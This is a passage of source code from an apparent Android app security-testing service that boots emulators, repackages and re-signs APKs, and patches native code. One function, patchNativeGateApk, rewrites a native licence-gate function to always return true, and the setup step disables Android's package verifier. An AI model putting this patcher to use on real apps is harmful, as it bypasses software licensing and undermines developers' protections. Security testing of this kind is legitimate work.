    const memoryMb = useSnapshot && snapshotHardware?.ramMb ? Math.min(4096, snapshotHardware.ramMb) : EMULATOR_MEMORY_MB;
    // An explicit ANDROID_EMULATOR_CORES wins over the snapshot profile. The
    // golden snapshot may predate the current emulator image, in which case it
    // cannot be restored anyway and the extra vCPUs make the cold boot usable.
    // A snapshot is only restorable with the vCPU count it was saved with.
    // The review container may allow more host CPUs, but the guest must match
    // the golden profile (for example 2 cores for API 28, 4 for API 30).
    const cores = useSnapshot && snapshotHardware?.cores
      ? Math.min(8, Math.max(1, snapshotHardware.cores))
      : EMULATOR_CORES;
    if (useSnapshot) {
      log("snapshot hardware", desiredAvd, `${memoryMb}MB`, `${cores} cores`);
      // Only pay the 946 MB page-in cost when the snapshot was just copied.
      // Repeated starts on an HDD otherwise spend a minute re-reading the same
      // immutable image before every boot.
      if (snapshotCopied) {
        const ramPath = path.join(os.homedir(), ".android", "avd", `${desiredAvd}.avd`, "snapshots", SNAPSHOT_NAME, "ram.bin");
        try {
          const size = fs.statSync(ramPath).size;
          if (size > 0) {
            log("preloading snapshot ram image", `${Math.round(size / 1024 / 1024)}MB`);
            await run(["sh", "-c", `cat ${JSON.stringify(ramPath)} > /dev/null`], { timeoutMs: 180000 });
          }
        } catch {
          // No snapshot file; the launch below falls back to a cold boot.
        }
      }
    }
    // Prewarm must cold boot (never restore the snapshot it is replacing) but
    // still keep snapshot saving enabled. `-no-snapshot` disables both load and
    // save; `-no-snapshot-load` only disables the load.
    const snapshotArgs = useSnapshot
      ? ["-snapshot", SNAPSHOT_NAME, "-no-snapshot-save"]
      : (PREWARM_MODE ? ["-no-snapshot-load"] : ["-no-snapshot"]);
    const args = [
      "-avd", desiredAvd,
      // Pin the port so adb never sees multiple emulator-55xx transports.
      "-port", "5554",
      "-no-window",
      "-no-audio",
      "-no-boot-anim",
      ...snapshotArgs,
      // gfxstream + SwiftShader leaks color buffers during rapid Flutter
      // transitions and eventually segfaults (SIGSEGV). Guest software
      // rendering avoids the host color-buffer path entirely.
      // Keep this set identical for cold boots, snapshot creation, and
      // snapshot restores. Quickboot rejects a snapshot when the renderer or
      // feature flags differ (gfxstream=0 vs gfxstream=1), which silently
      // turned every golden restore into a slow cold boot.
      "-gpu", String(launchGpuMode),
      // The AVD boots at the proven 720x1280 surface; the logical display is
      // overridden to 540x960 below so SurfaceFlinger composes ~45% fewer
      // pixels without changing the boot configuration.
      "-skin", "720x1280",
      "-accel", "on",
      "-memory", String(memoryMb),
      "-cores", String(cores),
    ];
    if (modernEmulator) args.push("-no-metrics");
    // Play Store images are production builds: -writable-system is rejected and
    // adb root is disabled. Keep the system partition read-only.
    if (requestedMode !== "playstore") args.push("-writable-system");
    const emulator = spawn(modernEmulator ? MODERN_EMULATOR_BIN : "emulator", args, { stdio: ["ignore", "pipe", "pipe"], detached: false });
    state.emulator = emulator;
    state.serial = "emulator-5554";
    state.avd = desiredAvd;
    state.apiLevel = desiredApi;
    state.mode = requestedMode;
    state.playstore = requestedMode === "playstore";
    state.external = false;
    state.fridaReady = false;
    state.fridaReason = requestedMode === "playstore"
      ? "Play Store system images are production builds and cannot be rooted, so Frida and Objection are unavailable. Use the default emulator for instrumentation, or an external rooted test device."
      : null;
    state.canSaveSnapshot = PREWARM_MODE;
    state.snapshotLoadFailed = false;
    emulator.stdout.on("data", (chunk) => log("[emulator]", String(chunk).trim().slice(0, 500)));
    emulator.stderr.on("data", (chunk) => {
      const line = String(chunk);
      // A disk-only snapshot can only be reverted offline; the emulator then
      // does its own cold boot. Do not restart it on top of that.
      if (/disk-only snapshot|Failed to load snapshot|snapshot failed to load/i.test(line)) {
        state.snapshotLoadFailed = true;
      }
      log("[emulator:err]", line.trim().slice(0, 500));
    });
    emulator.on("exit", (code, signal) => {
      // Emulator 33.1.24's launcher forks qemu and exits 0. Treat the wrapper
      // exit as fatal only when the qemu process is actually gone; otherwise
      // every ensureEmulator call would start another emulator on a new port.
      setTimeout(async () => {
        if (state.emulator !== emulator) return;
        const qemu = await run(["pgrep", "-f", "qemu-system-x86"], { timeoutMs: 8000 }).catch(() => null);
        if (qemu?.stdout?.trim()) return;
        state.ready = false;
        state.booting = null;
        state.emulator = null;
        state.serial = null;
        state.avd = null;
        state.fridaReady = false;
        state.fridaServer = null;
        stopEmulatorAdbProxy();
        const crashed = /SIG(?:SEGV|ABRT|BUS|ILL)/i.test(String(signal || "")) || (Number.isFinite(code) && code !== 0);
        if (!state.stopping && crashed
          && state.mode === "emulator"
          && state.emulatorFlavor !== "modern-swangle"
          && fs.existsSync(MODERN_EMULATOR_BIN)) {
          // The pinned legacy emulator's SwiftShader host renderer can crash
          // with ColorBuffer/SIGSEGV while a WebView or GL app is drawing.
          // Recover on the modern ANGLE/SwiftShader emulator instead of
          // restarting legacy and losing the installed app on the next snapshot.
          state.emulatorFlavor = "modern-swangle";
          log("emulator crashed; switching to modern swangle renderer for recovery", code ?? signal ?? "unknown");
        }
        if (!state.stopping) state.detail = `Emulator exited (${code ?? signal}).`;
        state.stopping = false;
        log("emulator exited", code, signal);
      }, 3000);
    });

    // QEMU can stay alive with no console/ADB listeners after a failed
    // restart. Waiting the full boot timeout leaves the device wedged forever
    // from the caller's perspective, so fail and clean up quickly.
    if (!(await waitForEmulatorPorts(EMULATOR_PORT_TIMEOUT_MS))) {
      await stopEmulator("emulator did not open console/ADB ports");
      throw new Error(`Emulator did not open its console/ADB ports within ${Math.round(EMULATOR_PORT_TIMEOUT_MS / 1000)}s.`);
    }
    const started = Date.now();
    // A working quickboot snapshot comes up in seconds. When it cannot be
    // loaded the emulator falls back to a cold boot by itself, so the wait
    // uses the cold-boot budget rather than a short snapshot-only timeout that
    // would restart the emulator mid-boot.
    const bootTimeout = BOOT_TIMEOUT_MS;
    checkBootAborted();
    const boot = await adb(["wait-for-device"], { timeoutMs: bootTimeout, signal: bootSignal });
    checkBootAborted();
    if (boot.code !== 0) {
      if (useSnapshot) {
        state.detail = `Snapshot boot failed for API ${desiredApi}; removing the snapshot so the next attempt can cold boot.`;
        removeEmulatorSnapshot(desiredAvd);
      } else {
        state.detail = `adb wait-for-device failed: ${boot.stderr || boot.stdout}`;
      }
      throw new Error(state.detail);
    }
    while (Date.now() - started < bootTimeout) {
      const completed = await adb(["shell", "getprop", "sys.boot_completed"], { timeoutMs: 15000 });
      if (completed.stdout.trim() === "1") {
        // adbd can report "offline" for a while after a slow boot. Reconnect
        // before declaring failure: restarting the whole emulator here was
        // burning the verification budget.
        const bootState = await adb(["get-state"], { timeoutMs: 5000 }).catch(() => null);
        if (!/^device$/m.test(String(bootState?.stdout || "").trim())) {
          log("adb is not online after boot; reconnecting", String(bootState?.stdout || "").trim() || "unknown");
          await adb(["reconnect", "offline"], { timeoutMs: 15000 }).catch(() => null);
          await adb(["kill-server"], { timeoutMs: 10000 }).catch(() => null);
          await adb(["start-server"], { timeoutMs: 15000 }).catch(() => null);
          checkBootAborted();
          await adb(["wait-for-device"], { timeoutMs: 60000, signal: bootSignal }).catch(() => null);
          checkBootAborted();
        }
        // Cosmetic device settings and the network handshake are not needed
        // before the first PoC. Run them in the background so a restored
        // snapshot is usable as soon as boot_completed flips.
        await adb(["shell", "wm size 540x960; wm density 240; input keyevent 224; input keyevent 82; svc power stayon true; settings put global window_animation_scale 0; settings put global transition_animation_scale 0; settings put global animator_duration_scale 0; settings put global stay_on_while_plugged_in 3; settings put global verifier_verify_adb_installs 0; settings put global package_verifier_enable 0"], { timeoutMs: 30000 }).catch(() => null);
        await refreshDisplaySize();
        const sdk = await adb(["shell", "getprop", "ro.build.version.sdk"], { timeoutMs: 15000 }).catch(() => null);
        const actualApi = Number(String(sdk?.stdout || "").trim()) || null;
        if (actualApi && Number(actualApi) !== Number(desiredApi)) {
          state.ready = false;
          state.detail = `AVD ${desiredAvd} booted API ${actualApi}, not requested API ${desiredApi}.`;
          throw new Error(state.detail);
        }
        state.apiLevel = actualApi || desiredApi;
        startEmulatorAdbProxy();
        // Trim background Google apps before handing the device to the suite or
        // the operator. Disabling is persistent for this AVD volume, so this is
        // cheap after the first boot.
        if (GOOGLE_BLOAT_PACKAGES.length) {
          await adb(["shell", `for p in ${GOOGLE_BLOAT_PACKAGES.join(" ")}; do pm disable-user --user 0 "$p" >/dev/null 2>&1; done`], { timeoutMs: 60000 }).catch(() => null);
        }
        if (useSnapshot && state.snapshotLoadFailed) {
          log("snapshot could not be restored; removing it from this volume");
          removeEmulatorSnapshot(desiredAvd);
        }
        if (!(await ensureSystemProviders())) {
          state.ready = false;
          state.detail = "Android booted but the system providers are not ready.";
          throw new Error(state.detail);
        }
        state.ready = true;
        state.detail = requestedMode === "playstore"
          ? `Play Store emulator API ${desiredApi} is ready. Sign in to Google Play and install the licensed app, then run the scan with external/installed-app mode.`
          : `Emulator API ${desiredApi} is ready.`;
        log("emulator ready", state.serial, requestedMode);
        void enableEmulatorNetwork().catch(() => null);
        return;
      }
      checkBootAborted();
      await sleep(3000);
      checkBootAborted();
    }
    if (useSnapshot) {
      state.detail = `Snapshot boot did not complete within ${Math.round(bootTimeout / 1000)}s for API ${desiredApi}; removing it so the next attempt can cold boot.`;
      // A hung restore keeps qemu running and blocks the next attempt.
      await stopEmulator("snapshot boot timeout").catch(() => null);
      removeEmulatorSnapshot(desiredAvd);
    } else {
      state.detail = `Emulator did not finish booting within ${Math.round(bootTimeout / 1000)}s.`;
    }
    throw new Error(state.detail);
  })();
  const finished = bootPromise.catch((error) => {
    if (!bootSignal.aborted) state.detail = String(error?.message || error);
    throw error;
  }).finally(() => {
    if (state.booting === finished) state.booting = null;
    if (state.bootAbort === bootController) state.bootAbort = null;
  });
  state.booting = finished;
  return state.booting;
}

// Serialize boots. Without this, several module requests can all observe a
// failed/empty boot state and start their own emulator and SDK install at the
// same time, which saturates the host and leaves duplicate qemu processes.
let emulatorBootQueue = Promise.resolve();
const EMULATOR_BOOT_TIMEOUT_MS = Number(process.env.ANDROID_BOOT_TIMEOUT_MS || 6 * 60 * 1000);
async function ensureEmulator(options = {}) {
  const previous = emulatorBootQueue;
  let release;
  emulatorBootQueue = new Promise((resolve) => { release = resolve; });
  // A stop during a boot used to leave the previous boot promise pending
  // forever, which wedged every later start behind the queue. Bound the wait
  // and the boot itself so the next start always gets a chance to run.
  await Promise.race([
    previous.catch(() => {}),
    new Promise((resolve) => setTimeout(resolve, EMULATOR_BOOT_TIMEOUT_MS + 60 * 1000)),
  ]);
  let bootTimer = null;
  try {
    return await Promise.race([
      ensureEmulatorUnlocked(options),
      new Promise((_, reject) => {
        bootTimer = setTimeout(() => {
          reject(Object.assign(new Error("Emulator boot timed out; the next start retries from a clean state."), { code: "BOOT_TIMEOUT" }));
        }, EMULATOR_BOOT_TIMEOUT_MS);
      }),
    ]);
  } catch (error) {
    if (error?.code === "BOOT_TIMEOUT") {
      log("emulator boot timed out; resetting device state");
      state.booting = null;
      state.ready = false;
      state.detail = error.message;
      await run(["pkill", "-f", "qemu-system-x86"], { timeoutMs: 10000 }).catch(() => null);
      await adb(["kill-server"], { timeoutMs: 10000 }).catch(() => null);
      state.emulator = null;
      state.serial = null;
    }
    throw error;
  } finally {
    if (bootTimer) clearTimeout(bootTimer);
    release();
  }
}

async function extractApks(file, tempRoot) {
  const target = path.join(tempRoot, "expanded");
  fs.mkdirSync(target, { recursive: true });
  const unzip = await run(["unzip", "-q", "-o", file, "-d", target], { timeoutMs: 120000, maxOutput: 20000 });
  if (unzip.code !== 0) throw new Error(`Could not extract package: ${unzip.stderr || unzip.stdout}`);
  const apks = [];
  const walk = (dir) => {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) walk(full);
      else if (entry.name.toLowerCase().endsWith(".apk")) apks.push(full);
    }
  };
  walk(target);
  return apks;
}

function pickBaseApk(apks) {
  return apks.find((file) => /^base\.apk$/i.test(path.basename(file)))
    || apks.find((file) => !/^config[._-]/i.test(path.basename(file)))
    || [...apks].sort((a, b) => fs.statSync(b).size - fs.statSync(a).size)[0]
    || null;
}

async function resolveToolApk(apkFile, filename, tempRoot) {
  const destination = path.join(tempRoot, "package.apk");
  const extension = path.extname(filename || apkFile).toLowerCase();
  if ([".xapk", ".apks", ".apkm", ".zip"].includes(extension)) {
    const discovered = await extractApks(apkFile, tempRoot);
    const base = pickBaseApk(discovered);
    if (!base) throw new Error(`No APK could be extracted from ${path.basename(apkFile)}.`);
    fs.copyFileSync(base, destination);
    return destination;
  }
  fs.copyFileSync(apkFile, destination);
  return destination;
}

async function deviceAbis() {
  const result = await adb(["shell", "getprop", "ro.product.cpu.abilist"], { timeoutMs: 15000 });
  const list = result.stdout.split(",").map((item) => item.trim()).filter(Boolean);
  if (list.length) return list;
  const fallback = await adb(["shell", "getprop", "ro.product.cpu.abi"], { timeoutMs: 15000 });
  const abi = fallback.stdout.trim();
  return abi ? [abi] : ["x86_64"];
}

async function deviceAbiState() {
  // Full getprop output is >20 KB. The default 6 KB cap hid
  // ro.product.cpu.abilist, so this reported known=false on every device and
  // disabled the ARM64 auto-extract path.
  const result = await adb(["shell", "getprop"], { timeoutMs: 15000, maxOutput: 256 * 1024 }).catch(() => null);
  const props = {};
  for (const line of String(result?.stdout || "").split(/\r?\n/)) {
    const match = line.match(/^\[([^\]]+)\]:\s*\[(.*)\]$/);
    if (match) props[match[1]] = match[2];
  }
  const abis = String(props["ro.product.cpu.abilist"] || "")
    .split(",").map((abi) => abi.trim()).filter(Boolean);
  if (!abis.length) {
    // Never let a truncated or malformed getprop dump disable the ARM-extract
    // checks; query the one property directly as a fallback.
    const direct = await adb(["shell", "getprop", "ro.product.cpu.abilist"], { timeoutMs: 15000 }).catch(() => null);
    abis.push(...String(direct?.stdout || "").split(",").map((abi) => abi.trim()).filter(Boolean));
  }
  return {
    known: abis.length > 0,
    abis,
    x86Guest: abis.some((abi) => abi.startsWith("x86")),
    isaArm64: String(props["ro.dalvik.vm.isa.arm64"] || "").trim(),
    isaArm: String(props["ro.dalvik.vm.isa.arm"] || "").trim(),
    bridge: String(props["ro.dalvik.vm.native.bridge"] || "").trim(),
    bridgeExec: String(props["ro.enable.native.bridge.exec"] || "").trim(),
  };
}

async function hasArmTranslator() {
  const paths = [
    "/system/lib64/libndk_translation.so",
    "/system/lib64/arm64/libndk_translation.so",
    "/system/lib64/libhoudini.so",
    "/system/lib/libndk_translation.so",
    "/system/lib/libhoudini.so",
  ];
  const result = await adb(["shell", "ls", ...paths], { timeoutMs: 15000 }).catch(() => null);
  if (!result) return null; // adb failed: inconclusive
  const stdout = String(result.stdout || "");
  const stderr = String(result.stderr || "");
  if (!stdout.trim()) {
    if (/No such file or directory/i.test(stderr)) return false;
    return null; // inconclusive: do not block on probe failure
  }
  return /lib(?:ndk_translation|houdini)/.test(stdout);
}

const SPLIT_ABI_TAGS = [
  ["x86_64", "x86_64"],
  ["x86", "x86"],
  ["arm64_v8a", "arm64-v8a"],
  ["arm64-v8a", "arm64-v8a"],
  ["armeabi_v7a", "armeabi-v7a"],
  ["armeabi-v7a", "armeabi-v7a"],
];

function splitTagForFile(file) {
  const lower = path.basename(file).toLowerCase();
  return SPLIT_ABI_TAGS.find(([tag]) => lower.includes(tag))?.[0] || null;
}

function splitAbiInfo(apks, deviceAbis = ["x86_64"]) {
  const available = [...new Set(apks.map(splitTagForFile).filter(Boolean))];
  const preferred = deviceAbis
    .map((abi) => available.find((tag) => SPLIT_ABI_TAGS.some(([candidate, mapped]) => candidate === tag && mapped === abi)))
    .find(Boolean) || null;
  return { available, preferred, incompatible: available.length > 0 && !preferred };
}

function filterCompatibleSplits(apks, deviceAbis = ["x86_64"]) {
  const info = splitAbiInfo(apks, deviceAbis);
  if (info.incompatible) return { apks: [], incompatible: true, available: info.available, deviceAbis };
  const filtered = apks.filter((file) => {
    const tag = splitTagForFile(file);
    if (!tag) return true;
    return tag === info.preferred;
  });
  return { apks: filtered.length ? filtered : apks, incompatible: false, available: info.available, deviceAbis };
}

async function listThirdPartyPackages() {
  const result = await adb(["shell", "pm", "list", "packages", "-3"], { timeoutMs: 30000 });
  return new Set(
    result.stdout.split(/\r?\n/)
      .map((line) => line.replace(/^package:/, "").trim())
      .filter(Boolean),
  );
}


// Android 11+ rejects APKs whose resources.arsc is deflated. Some uploaded
// ZIP-shaped builds and repacked APKs keep it compressed; zipalign only fixes
// alignment, not compression. Replace the entry with a stored copy before
// aligning and signing.
async function ensureStoredResourcesArsc(apkPath, tempRoot) {
  const listing = await run(["unzip", "-lv", apkPath], { timeoutMs: 30000, maxOutput: 20000 });
  const line = String(listing.stdout || "").split(/\r?\n/).find((item) => /\bresources\.arsc\s*$/.test(item));
  if (!line || !/\bDefl\b/.test(line)) return apkPath;
  const work = fs.mkdtempSync(path.join(tempRoot, "arsc-"));
  const out = path.join(tempRoot, "package-stored.apk");
  fs.copyFileSync(apkPath, out);
  const extracted = await run(["unzip", "-o", "-q", out, "resources.arsc", "-d", work], { timeoutMs: 60000, maxOutput: 8000 });
  if (extracted.code !== 0) return apkPath;
  const updated = await run(["zip", "-q", "-0", "-j", out, path.join(work, "resources.arsc")], { timeoutMs: 60000, maxOutput: 8000 });
  return updated.code === 0 ? out : apkPath;
}

function androidBuildTool(name) {
  const roots = ["/opt/android-sdk/build-tools", "/opt/android/build-tools"];
  for (const root of roots) {
    try {
      const versions = fs.readdirSync(root).sort((a, b) => b.localeCompare(a, undefined, { numeric: true }));
      for (const version of versions) {
        const candidate = path.join(root, version, name);
        if (fs.existsSync(candidate)) return candidate;
      }
    } catch { /* try the next root */ }
  }
  return name;
}

async function resignApk(apkPath, tempRoot) {
  // Keep one stable lab key. A per-install key makes every re-signed upgrade
  // collide with the previous install (UPDATE_INCOMPATIBLE).
  const keystore = path.join(DATA_DIR, "android-debug.keystore");
  const aligned = path.join(tempRoot, "package-aligned.apk");
  const signed = path.join(tempRoot, "package-signed.apk");
  if (!fs.existsSync(keystore)) {
    const keytool = await run([
      "keytool", "-genkeypair", "-noprompt",
      "-keystore", keystore,
      "-storepass", "android",
      "-keypass", "android",
      "-alias", "androiddebugkey",
      "-keyalg", "RSA",
      "-keysize", "2048",
      "-validity", "10000",
      "-dname", "CN=Android Debug,O=Android,C=US",
    ], { timeoutMs: 60000, maxOutput: 8000 });
    if (keytool.code !== 0) return null;
  }
  const prepared = await ensureStoredResourcesArsc(apkPath, tempRoot);
  const align = await run([androidBuildTool("zipalign"), "-p", "-f", "4", prepared, aligned], { timeoutMs: 60000, maxOutput: 8000 });
  if (align.code !== 0) return null;
  const sign = await run([
    androidBuildTool("apksigner"), "sign",
    "--ks", keystore,
    "--ks-pass", "pass:android",
    "--key-pass", "pass:android",
    "--out", signed,
    aligned,
  ], { timeoutMs: 120000, maxOutput: 8000 });
  if (sign.code !== 0 || !fs.existsSync(signed)) return null;
  return signed;
}

// Last-resort emulator remediation: when no available AVD can execute the
// package's native ABIs, remove the native library payload from the test copy
// and re-sign it. Java/Kotlin components can still be exercised and the report
// records that the libraries were stripped from the build under test.
async function stripNativeLibrariesFromApks(apks, tempRoot) {
  const work = path.join(tempRoot, "native-strip");
  fs.rmSync(work, { recursive: true, force: true });
  fs.mkdirSync(work, { recursive: true });
  const stripped = [];
  for (const [index, apk] of (Array.isArray(apks) ? apks : []).entries()) {
    const apkWork = path.join(work, String(index));
    fs.mkdirSync(apkWork, { recursive: true });
    const copy = path.join(apkWork, path.basename(apk));
    fs.copyFileSync(apk, copy);
    await run(["zip", "-q", "-d", copy, "lib/*"], { timeoutMs: 60000, maxOutput: 4000 }).catch(() => null);
    await run(["zip", "-q", "-d", copy, "META-INF/*.SF", "META-INF/*.RSA", "META-INF/*.DSA", "META-INF/*.EC", "META-INF/MANIFEST.MF"], { timeoutMs: 60000, maxOutput: 4000 }).catch(() => null);
    const listing = await run(["unzip", "-l", copy], { timeoutMs: 30000, maxOutput: 30000 }).catch(() => null);
    if (/\slib\//.test(String(listing?.stdout || ""))) return null;
    const signed = await resignApk(copy, apkWork);
    if (!signed) return null;
    const out = path.join(work, `signed-${index}-${path.basename(apk)}`);
    fs.copyFileSync(signed, out);
    stripped.push(out);
  }
  return stripped.length ? stripped : null;
}

// Native license gates cannot be fixed reliably with a Java hook on every
// device (the JNI method may be registered after the hook or run through ARM
// translation). Patch the uploaded build's gate function to return true and
// install the patched build. The original signed APK is never modified.
const NATIVE_GATE_PATCH = {
  AArch64: [0x20, 0x00, 0x80, 0x52, 0xc0, 0x03, 0x5f, 0xd6], // mov w0,#1; ret
  ARM: [0x01, 0x00, 0xa0, 0xe3, 0x1e, 0xff, 0x2f, 0xe1], // movs r0,#1; bx lr
  "Advanced Micro Devices X86-64": [0xb8, 0x01, 0x00, 0x00, 0x00, 0xc3], // mov eax,1; ret
  "Intel 80386": [0xb8, 0x01, 0x00, 0x00, 0x00, 0xc3],
};

function parseReadelfSections(text) {
  const sections = [];
  for (const line of String(text || "").split(/\r?\n/)) {
    const match = line.match(/^\s*\[\s*\d+\]\s+(\S+)\s+\S+\s+([0-9a-fA-F]+)\s+([0-9a-fA-F]+)\s+([0-9a-fA-F]+)/);
    if (!match) continue;
    const [, name, address, offset, size] = match;
    sections.push({ name, address: parseInt(address, 16), offset: parseInt(offset, 16), size: parseInt(size, 16) });
  }
  return sections;
}

async function patchNativeGateApk(apkPath, tempRoot, hints = []) {
  const gateHints = (Array.isArray(hints) ? hints : [])
    .filter((hint) => hint?.className && hint?.method && hint?.library);
  if (!gateHints.length) return null;
  const dir = path.join(tempRoot, "native-gate-patch");
  fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(dir, { recursive: true });
  const unzip = await run(["unzip", "-q", apkPath, "-d", dir], { timeoutMs: 120000, maxOutput: 10000 });
  if (unzip.code !== 0) return null;
  let patched = 0;
  const patchedFiles = [];
  for (const hint of gateHints) {
    const library = String(hint.library || "").replace(/^lib\//i, "").replace(/\.so$/i, "");
    if (!library) continue;
    const symbol = `Java_${String(hint.className).replace(/\./g, "_")}_${hint.method}`;
    let abis = [];
    try { abis = fs.readdirSync(path.join(dir, "lib")); } catch { continue; }
    for (const abi of abis) {
      const file = path.join(dir, "lib", abi, `lib${library}.so`);
      if (!fs.existsSync(file)) continue;
      const header = await run(["readelf", "-h", file], { timeoutMs: 20000, maxOutput: 8000 }).catch(() => null);
      const machine = String(header?.stdout || "").match(/Machine:\s*([^\n]+)/)?.[1]?.trim();
      const bytes = NATIVE_GATE_PATCH[machine];
      if (!bytes) continue;
      const symbols = await run(["readelf", "-sW", file], { timeoutMs: 30000, maxOutput: 40000 }).catch(() => null);
      const symbolLine = String(symbols?.stdout || "").split(/\r?\n/).find((line) => line.includes(symbol));
      if (!symbolLine) continue;
      const address = parseInt(String(symbolLine).trim().split(/\s+/)[1], 16);
      if (!Number.isFinite(address)) continue;
      const sections = parseReadelfSections((await run(["readelf", "-SW", file], { timeoutMs: 30000, maxOutput: 40000 }))?.stdout);
      const section = sections.find((item) => address >= item.address && address < item.address + item.size && item.offset > 0);
      if (!section) continue;
      const offset = section.offset + (address - section.address);
      try {
        const fd = fs.openSync(file, "r+");
        fs.writeSync(fd, Buffer.from(bytes), 0, bytes.length, offset);
        fs.closeSync(fd);
        patched += 1;
        patchedFiles.push(`${abi}/lib${library}.so ${symbol}`);
      } catch { /* leave the original function in place */ }
    }
  }
  if (!patched) return null;
  const patchedApk = path.join(tempRoot, "native-gate-patched.apk");
  const zipped = await run(["sh", "-c", `cd ${dir} && zip -qr ${patchedApk} . -x 'lib/*' -x 'resources.arsc' && zip -qr0 ${patchedApk} lib resources.arsc`], { timeoutMs: 120000, maxOutput: 10000 });
  if (zipped.code !== 0 || !fs.existsSync(patchedApk)) return null;
  const signed = await resignApk(patchedApk, tempRoot);
  if (!signed) return null;
  return { signed, patched: patchedFiles };
}

// Android's x86_64 NDK translation layer does not implement a few ARM64
// system-register reads used by Go's runtime. Patch the executable segments
// in the test copy so the translated app can start on the x86_64 emulator.
const ARM64_TRANSLATOR_PATCH_RULES = [
  {
    id: "cntpct-to-cntvct",
    match: (word) => ((word & 0xffffffe0) >>> 0) === 0xd53be000, // mrs xN, cntpct_el0
    replace: (word) => (word | 0x40) >>> 0, // mrs xN, cntvct_el0
  },
  {
    id: "id-register-to-zero",
    match: (word) => ((word & 0xffff0000) >>> 0) === 0xd5380000, // mrs xN, S3_0_C0_*
    replace: (word) => (0xd2800000 | (word & 0x1f)) >>> 0, // mov xN, #0
  },
];

function arm64ExecutableSegments(buffer) {
  if (!Buffer.isBuffer(buffer) || buffer.length < 64) return [];
  if (buffer.toString("ascii", 0, 4) !== "\x7fELF") return [];
  if (buffer[4] !== 2 || buffer[5] !== 1) return [];
  if (buffer.readUInt16LE(18) !== 183) return []; // EM_AARCH64
  const phoff = Number(buffer.readBigUInt64LE(0x20));
  const phentsize = buffer.readUInt16LE(0x36);
  const phnum = buffer.readUInt16LE(0x38);
  if (!Number.isFinite(phoff) || phentsize < 56 || !phnum) return [];
  const ranges = [];
  for (let index = 0; index < phnum; index += 1) {
    const offset = phoff + index * phentsize;
    if (offset + 56 > buffer.length) break;
    const type = buffer.readUInt32LE(offset);
    const flags = buffer.readUInt32LE(offset + 4);
    const fileOffset = Number(buffer.readBigUInt64LE(offset + 8));
    const fileSize = Number(buffer.readBigUInt64LE(offset + 32));
    if (type !== 1 || !(flags & 1) || !Number.isFinite(fileOffset) || !Number.isFinite(fileSize)) continue;
    if (fileOffset <= 0 || fileSize <= 0 || fileOffset + fileSize > buffer.length) continue;
    ranges.push([fileOffset, fileOffset + fileSize]);
  }
  return ranges;
}

function patchArm64TranslatorBuffer(buffer) {
  const hits = [];
  const seen = new Set();
  for (const [start, end] of arm64ExecutableSegments(buffer)) {
    let pos = start + ((4 - (start % 4)) % 4);
    for (; pos + 4 <= end; pos += 4) {
      if (seen.has(pos)) continue;
      seen.add(pos);
      const before = buffer.readUInt32LE(pos);
      for (const rule of ARM64_TRANSLATOR_PATCH_RULES) {
        if (!rule.match(before)) continue;
        const after = rule.replace(before);
        if (after === before) break;
        buffer.writeUInt32LE(after >>> 0, pos);
        hits.push({ offset: pos, before, after, rule: rule.id });
        break;
      }
    }
  }
  return hits;
}

async function patchArm64TranslatorApks(apks, tempRoot) {
  const list = Array.isArray(apks) ? apks : [];
  if (!list.length) return null;
  const workRoot = path.join(tempRoot, "arm64-translator");
  fs.mkdirSync(workRoot, { recursive: true });
  const prepared = [];
  const patched = [];
  for (const [index, apkPath] of list.entries()) {
    const listing = await run(["unzip", "-Z1", apkPath], { timeoutMs: 30000, maxOutput: 40000 }).catch(() => null);
    const libraries = String(listing?.stdout || "")
      .split(/\r?\n/)
      .map((item) => item.trim())
      .filter((item) => /^lib\/arm64-v8a\/[^/]+\.so$/i.test(item));
    if (!libraries.length) {
      prepared.push({ index, source: apkPath, changed: false });
      continue;
    }
    const work = path.join(workRoot, `apk-${index}`);
    fs.mkdirSync(work, { recursive: true });
    const unzip = await run(["unzip", "-q", apkPath, "-d", work], { timeoutMs: 120000, maxOutput: 12000 }).catch(() => null);
    if (unzip?.code !== 0) {
      prepared.push({ index, source: apkPath, changed: false });
      continue;
    }
    const patchedLibraries = [];
    for (const rel of libraries) {
      const file = path.join(work, ...rel.split("/"));
      if (!fs.existsSync(file)) continue;
      const buffer = fs.readFileSync(file);
      const hits = patchArm64TranslatorBuffer(buffer);
      if (!hits.length) continue;
      fs.writeFileSync(file, buffer);
      patchedLibraries.push(rel);
      const ruleCounts = {};
      for (const hit of hits) ruleCounts[hit.rule] = (ruleCounts[hit.rule] || 0) + 1;
      patched.push({ apk: path.basename(apkPath), library: rel, count: hits.length, rules: ruleCounts });
      log("ARM64 translator patch", rel, JSON.stringify(ruleCounts), `(${hits.length} instruction(s))`);
    }
    if (!patchedLibraries.length) {
      prepared.push({ index, source: apkPath, changed: false });
      continue;
    }
    const copy = path.join(workRoot, `patched-${index}.apk`);
    fs.copyFileSync(apkPath, copy);
    for (const rel of patchedLibraries) {
      const command = `cd ${shellQuote(work)} && zip -q -d ${shellQuote(copy)} ${shellQuote(rel)} && zip -q -0 ${shellQuote(copy)} ${shellQuote(rel)}`;
      const updated = await run(["sh", "-c", command], { timeoutMs: 60000, maxOutput: 8000 }).catch(() => null);
      if (updated?.code !== 0) {
        log("ARM64 translator patch repack failed", path.basename(apkPath), rel, String(updated?.stderr || "").slice(0, 200));
        return null;
      }
    }
    prepared.push({ index, source: copy, changed: true });
  }
  if (!patched.length) return null;
  const signed = [];
  for (const [position, item] of prepared.entries()) {
    const signRoot = path.join(workRoot, `sign-${position}`);
    fs.mkdirSync(signRoot, { recursive: true });
    const result = await resignApk(item.source, signRoot);
    if (!result) {
      log("ARM64 translator patch re-sign failed", path.basename(list[item.index] || "split.apk"));
      return null;
    }
    const destination = path.join(workRoot, `${position}-${path.basename(list[item.index] || "split.apk")}`);
    fs.copyFileSync(result, destination);
    signed.push(destination);
  }
  return { apks: signed, patched };
}

async function switchToModernEmulatorForTranslatedApp() {
  if (state.mode !== "emulator" || state.emulatorFlavor === "modern-swangle") return false;
  if (!fs.existsSync(MODERN_EMULATOR_BIN)) {
    log("modern emulator is not installed; keeping the current emulator");
    return false;
  }
  const lease = state.deviceReviewId || null;
  state.emulatorFlavor = "modern-swangle";
  log("switching to modern emulator with ANGLE/SwiftShader renderer for translated GL app");
  await stopEmulator("switching to modern emulator renderer").catch(() => null);
  await ensureEmulator({ mode: "emulator" }).catch(() => null);
  if (!state.ready) {
    state.emulatorFlavor = "legacy";
    log("modern emulator did not become ready; reverting to the pinned emulator");
    return false;
  }
  state.deviceReviewId = lease;
  await ensurePackageManager().catch(() => null);
  log("modern emulator ready", state.serial, MODERN_EMULATOR_GPU);
